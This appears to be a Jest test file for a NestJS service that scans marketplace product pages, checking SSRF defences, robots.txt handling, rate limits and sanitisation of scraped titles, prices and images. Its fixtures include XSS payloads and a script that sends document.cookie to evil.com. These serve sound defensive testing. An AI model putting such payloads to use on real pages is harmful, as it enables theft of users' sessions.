import { BadRequestException, Logger } from '@nestjs/common';
import { Marketplace } from '../../../generated/prisma/client';
import { egressDns } from '../shared/http/egress-guard';
import { egressTransport } from '../shared/http/safe-fetch';
import { MarketplaceProviderRegistry } from './marketplace-provider.registry';
import { PRODUCT_SCAN_HOSTS } from './product-scan-hosts';
import { AmazonProvider } from './providers/amazon.provider';
import { AwinGenericProvider } from './providers/awin-generic.provider';
import { MercadoLivreProvider } from './providers/mercado-livre.provider';
import { AliExpressProvider } from './providers/aliexpress.provider';
import { HpProvider } from './providers/hp.provider';
import {
  ProductPageScannerService,
  SCAN_MAX_PER_MARKETPLACE_PER_MINUTE,
  ScanUnavailableError,
} from './product-page-scanner.service';

const AMZ = 'AMAZON' as Marketplace;
const AWIN = 'AWIN_OUTRAS' as Marketplace;
const HOST = 'www.amazon.com.br';
const PAGE = `https://${HOST}/dp/B0SECRET123?tag=meu-tag`;
const ROBOTS = `https://${HOST}/robots.txt`;
const IMG = 'https://m.media-amazon.com/images/I/p.jpg';
const ML = 'MERCADO_LIVRE' as Marketplace;
const ALI = 'ALIEXPRESS' as Marketplace;
const HP = 'HP' as Marketplace;

const respond =
  (body: string | null, status = 200, headers: Record<string, string> = {}) =>
  () =>
    new Response(body, { status, headers });
const htmlOf = (body: string) => respond(body, 200, { 'content-type': 'text/html; charset=utf-8' });
const ld = (json: unknown) =>
  `<script type="application/ld+json">${typeof json === 'string' ? json : JSON.stringify(json)}</script>`;
const og = (property: string, content: string) =>
  `<meta property="${property}" content="${content}">`;

describe('ProductPageScannerService (BR-MON-006: leitura da página só na pré-visualização)', () => {
  let routes: Record<string, () => Response>;
  let fetchSpy: jest.SpyInstance;
  let dnsSpy: jest.SpyInstance;
  let warn: jest.SpyInstance;
  let scanner: ProductPageScannerService;

  const calls = () => fetchSpy.mock.calls.map(([url]) => String(url));
  const build = () => {
    const registry = {
      resolve: (m: Marketplace) => {
        if (m === AMZ) return new AmazonProvider();
        if (m === ML) return new MercadoLivreProvider();
        if (m === ALI) return new AliExpressProvider();
        if (m === HP) return new HpProvider({} as never);
        if (m === AWIN) return new AwinGenericProvider({} as never);
        throw new Error('sem provider');
      },
    } as unknown as MarketplaceProviderRegistry;
    return new ProductPageScannerService(registry, { get: () => 'https://sil.app' } as never);
  };

  beforeEach(() => {
    dnsSpy = jest.spyOn(egressDns, 'lookup').mockResolvedValue([{ address: '93.184.216.34' }]);
    // O transporte de URL do usuário (node:https) não existe em teste: os mocks de `fetch` continuam valendo.
    jest
      .spyOn(egressTransport, 'fetch')
      .mockImplementation((url, init) =>
        fetch(url, { ...init, redirect: 'manual' } as RequestInit),
      );
    warn = jest.spyOn(Logger.prototype, 'warn').mockImplementation();
    routes = { [ROBOTS]: respond('', 404), [PAGE]: htmlOf('') };
    fetchSpy = jest.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const route = routes[String(input)];
      if (!route) throw new Error(`rota inesperada: ${String(input)}`);
      return route();
    });
    scanner = build();
  });

  afterEach(() => jest.restoreAllMocks());

  describe('política de domínio: antes de qualquer rede', () => {
    it.each([
      ['lookalike com sufixo', 'https://www.amazon.com.br.evil.com/dp/X'],
      ['lookalike sem ponto', 'https://evilamazon.com.br/dp/X'],
      ['credencial na URL', `https://user@${HOST}/dp/X`],
      ['credencial que disfarça o host', `https://${HOST}@evil.com/dp/X`],
      ['http', `http://${HOST}/dp/X`],
      ['porta fora do padrão', `https://${HOST}:8443/dp/X`],
      ['loopback', 'https://localhost/dp/X'],
      ['metadata da nuvem', 'https://169.254.169.254/latest/meta-data'],
      ['IP privado', 'https://10.0.0.5/dp/X'],
      ['outra loja', 'https://www.mercadolivre.com.br/MLB-1'],
      ['URL inválida', 'não é url'],
    ])('%s: 400 amigável e ZERO requisição (nem DNS)', async (_name, url) => {
      await expect(scanner.scan(AMZ, url)).rejects.toBeInstanceOf(BadRequestException);
      expect(fetchSpy).not.toHaveBeenCalled();
      expect(dnsSpy).not.toHaveBeenCalled();
    });

    it('loja sem provider, ou sem lista de domínios (Awin genérica): recusa sem requisição', async () => {
      await expect(scanner.scan('SEM_PROVIDER' as Marketplace, PAGE)).rejects.toBeInstanceOf(
        BadRequestException,
      );
      await expect(scanner.scan(AWIN, PAGE)).rejects.toBeInstanceOf(BadRequestException);
      expect(fetchSpy).not.toHaveBeenCalled();
    });

    it.each([
      'https://evil.amazon.com.br/dp/X',
      'https://amazon.com.br.evil.com/dp/X',
      'https://evilamazon.com.br/dp/X',
      'https://x.amazon.com.br/dp/X',
    ])('lista exata (Amazon): %s recusado sem requisição', async (url) => {
      await expect(scanner.scan(AMZ, url)).rejects.toBeInstanceOf(BadRequestException);
      expect(fetchSpy).not.toHaveBeenCalled();
      expect(dnsSpy).not.toHaveBeenCalled();
    });

    it.each([
      [ML, 'https://evil.mercadolivre.com.br/MLB-1'],
      [ML, 'https://lista.mercadolivre.com.br/MLB-1'],
      [ML, 'https://mercadolivre.com.br.evil.com/MLB-1'],
      [ALI, 'https://evil.aliexpress.com/item/1.html'],
      [ALI, 'https://br.aliexpress.com/item/1.html'],
      [ALI, 'https://aliexpress.com.br.evil.com/item/1.html'],
    ])('subdomínio inventado de loja grande (%s %s): recusado sem requisição', async (m, url) => {
      await expect(scanner.scan(m, url)).rejects.toBeInstanceOf(BadRequestException);
      expect(fetchSpy).not.toHaveBeenCalled();
    });

    it.each([
      [AMZ, 'https://www.amazon.com.br/dp/X'],
      [ML, 'https://produto.mercadolivre.com.br/MLB-1'],
      [ALI, 'https://pt.aliexpress.com/item/1.html'],
    ])('host de produto conhecido (%s %s): aceito', async (m, url) => {
      const host = new URL(url).hostname;
      routes[`https://${host}/robots.txt`] = respond('', 404);
      routes[url] = htmlOf(og('og:title', 'Ok'));
      await expect(scanner.scan(m, url)).resolves.toEqual({ title: 'Ok' });
    });

    it('loja com provider mas SEM entrada no mapa: 400 e nenhuma requisição', async () => {
      const original = PRODUCT_SCAN_HOSTS.HP;
      delete PRODUCT_SCAN_HOSTS.HP;
      try {
        await expect(scanner.scan(HP, 'https://www.hp.com/p/1')).rejects.toBeInstanceOf(
          BadRequestException,
        );
        expect(fetchSpy).not.toHaveBeenCalled();
      } finally {
        PRODUCT_SCAN_HOSTS.HP = original;
      }
    });

    it('aceita o domínio exato (sem www)', async () => {
      routes['https://amazon.com.br/robots.txt'] = respond('', 404);
      routes['https://amazon.com.br/dp/X'] = htmlOf(og('og:title', 'Apex'));
      await expect(scanner.scan(AMZ, 'https://amazon.com.br/dp/X')).resolves.toEqual({
        title: 'Apex',
      });
    });
  });

  describe('leitura educada: para sem tentar de novo', () => {
    it('lê robots.txt e a página, com User-Agent identificado, sem cookie', async () => {
      routes[PAGE] = htmlOf(og('og:title', 'Fone'));
      await scanner.scan(AMZ, PAGE);
      expect(calls()).toEqual([ROBOTS, PAGE]);
      for (const [, init] of fetchSpy.mock.calls) {
        expect(init.redirect).toBe('manual');
        expect(init.headers['User-Agent']).toBe('SILBot/1.0 (+https://sil.app)');
        expect(init.headers.Cookie).toBeUndefined();
      }
    });

    it('robots Disallow: não lê a página', async () => {
      routes[ROBOTS] = respond('User-agent: *\nDisallow: /dp/', 200);
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
      expect(calls()).toEqual([ROBOTS]);
    });

    it.each([403, 429, 503])('status %i na página: para, uma só tentativa', async (status) => {
      routes[PAGE] = respond('', status);
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
      expect(calls().filter((u) => u === PAGE)).toHaveLength(1);
    });

    it.each([403, 429])('status %i no robots.txt: para antes da página', async (status) => {
      routes[ROBOTS] = respond('', status);
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
      expect(calls()).toEqual([ROBOTS]);
    });

    it('CAPTCHA no corpo: devolve vazio e não extrai nada', async () => {
      routes[PAGE] = htmlOf(`<title>Just a moment...</title>${og('og:title', 'X')}`);
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
    });

    it('redirect para OUTRO host: para e não segue', async () => {
      routes[PAGE] = respond(null, 302, { location: 'https://evil.com/dp/X' });
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
      expect(calls()).not.toContain('https://evil.com/dp/X');
    });

    it('host da loja que resolve para IP interno ou metadata: sem requisição', async () => {
      dnsSpy.mockResolvedValue([{ address: '169.254.169.254' }]);
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
      expect(fetchSpy).not.toHaveBeenCalled();
    });

    it('corpo acima de 1 MB: devolve vazio', async () => {
      routes[PAGE] = htmlOf(`${og('og:title', 'X')}${'a'.repeat(1_000_001)}`);
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
    });

    it.each(['application/json', 'application/pdf', 'image/png', 'text/plain'])(
      'content-type %s: não lê',
      async (type) => {
        routes[PAGE] = respond(og('og:title', 'X'), 200, { 'content-type': type });
        await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
      },
    );

    it('rede cai: devolve vazio, não lança', async () => {
      routes[PAGE] = () => {
        throw new Error('ECONNRESET');
      };
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
    });

    it('limite por loja: passou do teto no minuto, não faz mais requisição', async () => {
      for (let i = 0; i < SCAN_MAX_PER_MARKETPLACE_PER_MINUTE; i += 1) {
        await scanner.scan(AMZ, PAGE);
      }
      fetchSpy.mockClear();
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
      expect(fetchSpy).not.toHaveBeenCalled();
    });

    it('o log nunca leva a URL completa nem o corpo', async () => {
      routes[PAGE] = respond('segredo-no-corpo', 429);
      await scanner.scan(AMZ, PAGE).catch(() => undefined);
      const logged = JSON.stringify(warn.mock.calls);
      expect(logged).toContain('AMAZON');
      expect(logged).not.toMatch(/B0SECRET123|meu-tag|segredo-no-corpo|amazon\.com\.br/);
    });
    it('hosts inventados da mesma loja dividem a cota e não crescem o mapa de limites', async () => {
      for (let i = 0; i < 1000; i += 1) {
        const url = `https://x${i}.amazon.com.br/dp/X`;
        routes[`https://x${i}.amazon.com.br/robots.txt`] = respond('', 404);
        routes[url] = htmlOf('');
        await scanner.scan(AMZ, url).catch(() => undefined);
      }
      const hits = (scanner as unknown as { hits: Map<string, number[]> }).hits;
      expect(hits.size).toBeLessThanOrEqual(1);
      expect(fetchSpy.mock.calls.length).toBeLessThanOrEqual(
        SCAN_MAX_PER_MARKETPLACE_PER_MINUTE * 2,
      );
    });

    it('URL recusada pela política não gasta a cota de leitura', async () => {
      for (let i = 0; i < SCAN_MAX_PER_MARKETPLACE_PER_MINUTE + 5; i += 1) {
        await scanner.scan(AMZ, 'https://evil.com/dp/X').catch(() => undefined);
      }
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({});
    });

    it('URL acima de 2048 caracteres: 400 e zero requisição', async () => {
      await expect(scanner.scan(AMZ, `${PAGE}&x=${'a'.repeat(2100)}`)).rejects.toBeInstanceOf(
        BadRequestException,
      );
      expect(fetchSpy).not.toHaveBeenCalled();
    });

    it('redirect para o mesmo host em outra porta: para', async () => {
      routes[PAGE] = respond(null, 302, { location: `https://${HOST}:8443/dp/X` });
      await expect(scanner.scan(AMZ, PAGE)).rejects.toBeInstanceOf(ScanUnavailableError);
      expect(calls().some((u) => u.includes(':8443'))).toBe(false);
    });
  });

  describe('extração: só dados, conteúdo é não confiável', () => {
    it('itemprop=price solto (pode ser item relacionado) não vale como preço', async () => {
      routes[PAGE] = htmlOf(
        `${og('og:title', 'P')}<div><span itemprop="price" content="1.00">x</span><meta itemprop="price" content="2.00"><meta name="price" content="3.00"></div>`,
      );
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({ title: 'P' });
    });

    it('lê JSON-LD de Product/Offer', async () => {
      routes[PAGE] = htmlOf(
        ld({
          '@context': 'https://schema.org',
          '@type': 'Product',
          name: 'Fone &amp; Cia',
          image: [IMG],
          offers: { '@type': 'Offer', price: '1299.90', priceCurrency: 'brl' },
        }),
      );
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({
        title: 'Fone & Cia',
        imageUrl: IMG,
        price: 1299.9,
        currency: 'BRL',
      });
    });

    it('lê JSON-LD em @graph e preço com vírgula decimal', async () => {
      routes[PAGE] = htmlOf(
        ld({
          '@graph': [
            { '@type': 'Product', name: 'P', offers: [{ '@type': 'Offer', price: '49,90' }] },
          ],
        }),
      );
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({ title: 'P', price: 49.9 });
    });

    it('cai para og:title, og:image e product:price quando não há JSON-LD', async () => {
      routes[PAGE] = htmlOf(
        [
          og('og:title', 'Titulo OG'),
          og('og:image', IMG),
          og('product:price:amount', '25.50'),
          og('product:price:currency', 'BRL'),
        ].join('\n'),
      );
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({
        title: 'Titulo OG',
        imageUrl: IMG,
        price: 25.5,
        currency: 'BRL',
      });
    });

    it('HTML malicioso: tag, script e onerror no título não viram HTML nem controle', async () => {
      routes[PAGE] = htmlOf(`
        <script>fetch('https://evil.com/?c='+document.cookie)</script>
        ${og('og:title', '&lt;img src=x onerror=alert(1)&gt;Fone&lt;script&gt;alert(2)&lt;/script&gt;&#0;&#7;ok')}
        <img src=x onerror="alert(3)">`);
      const result = await scanner.scan(AMZ, PAGE);
      expect(Object.keys(result)).toEqual(['title']);
      expect(result.title).toContain('Fone');
      expect(result.title).not.toMatch(/[<>]/);
      // eslint-disable-next-line no-control-regex
      expect(result.title).not.toMatch(/[\u0000-\u001f]/);
    });

    it('título longo é cortado em 200 caracteres; tag acima de 2000 caracteres é ignorada', async () => {
      routes[PAGE] = htmlOf(og('og:title', 'a'.repeat(1500)));
      expect((await scanner.scan(AMZ, PAGE)).title).toHaveLength(200);
      routes[PAGE] = htmlOf(og('og:title', 'a'.repeat(50_000)));
      scanner = build();
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({});
    });

    it('JSON-LD gigante, fundo demais ou inválido é ignorado sem travar', async () => {
      routes[PAGE] = htmlOf(ld(`{"@type":"Product","name":"${'a'.repeat(300_000)}"}`));
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({});

      let deep: unknown = { '@type': 'Product', name: 'fundo' };
      for (let i = 0; i < 50; i += 1) deep = { '@graph': [deep] };
      routes[PAGE] = htmlOf(ld(deep));
      scanner = build();
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({});

      routes[PAGE] = htmlOf(ld('{ não é json'));
      scanner = build();
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({});
    });

    it.each(['-5', '0', 'NaN', 'Infinity', '1e999', 'abc', '1,299.90', '99999999999'])(
      'preço inválido %s é ignorado',
      async (price) => {
        routes[PAGE] = htmlOf(
          ld({ '@type': 'Product', name: 'P', offers: { '@type': 'Offer', price } }),
        );
        await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({ title: 'P' });
      },
    );

    it('preço numérico negativo no JSON-LD é ignorado', async () => {
      routes[PAGE] = htmlOf(
        ld({ '@type': 'Product', name: 'P', offers: [{ '@type': 'Offer', price: -1 }] }),
      );
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({ title: 'P' });
    });

    it.each([
      'https://evil.com/p.jpg',
      'https://www.amazon.com.br.evil.com/p.jpg',
      'https://images.amazon.com/p.jpg',
      'https://evil.amazon.com.br/p.jpg',
      'http://m.media-amazon.com/p.jpg',
      'https://u:p@m.media-amazon.com/p.jpg',
      'https://m.media-amazon.com:8443/p.jpg',
      'https://m.media-amazon.com.evil.com/p.jpg',
      'data:image/png;base64,AAAA',
      'javascript:alert(1)',
      '//evil.com/p.jpg',
    ])('imagem fora da regra é descartada: %s', async (image) => {
      routes[PAGE] = htmlOf(og('og:title', 'P') + og('og:image', image));
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({ title: 'P' });
    });

    it('CDN de imagem vale só na loja dona dela: m.media-amazon.com na Amazon sim, no Mercado Livre não', async () => {
      const mlPage = 'https://produto.mercadolivre.com.br/MLB-1';
      routes['https://produto.mercadolivre.com.br/robots.txt'] = respond('', 404);
      routes[mlPage] = htmlOf(og('og:image', IMG));
      await expect(scanner.scan(ML, mlPage)).resolves.toEqual({});
      routes[mlPage] = htmlOf(og('og:image', 'https://http2.mlstatic.com/D_1.jpg'));
      await expect(scanner.scan(ML, mlPage)).resolves.toEqual({
        imageUrl: 'https://http2.mlstatic.com/D_1.jpg',
      });
      routes[PAGE] = htmlOf(og('og:image', IMG));
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({ imageUrl: IMG });
    });

    it('imagem relativa resolve para o host da própria página', async () => {
      routes[PAGE] = htmlOf(og('og:image', '/img/p.jpg'));
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({
        imageUrl: `https://${HOST}/img/p.jpg`,
      });
    });

    it('moeda inválida é ignorada, preço fica', async () => {
      routes[PAGE] = htmlOf(
        og('product:price:amount', '5') + og('product:price:currency', '&lt;b&gt;x&lt;/b&gt;'),
      );
      await expect(scanner.scan(AMZ, PAGE)).resolves.toEqual({ price: 5 });
    });
  });
});
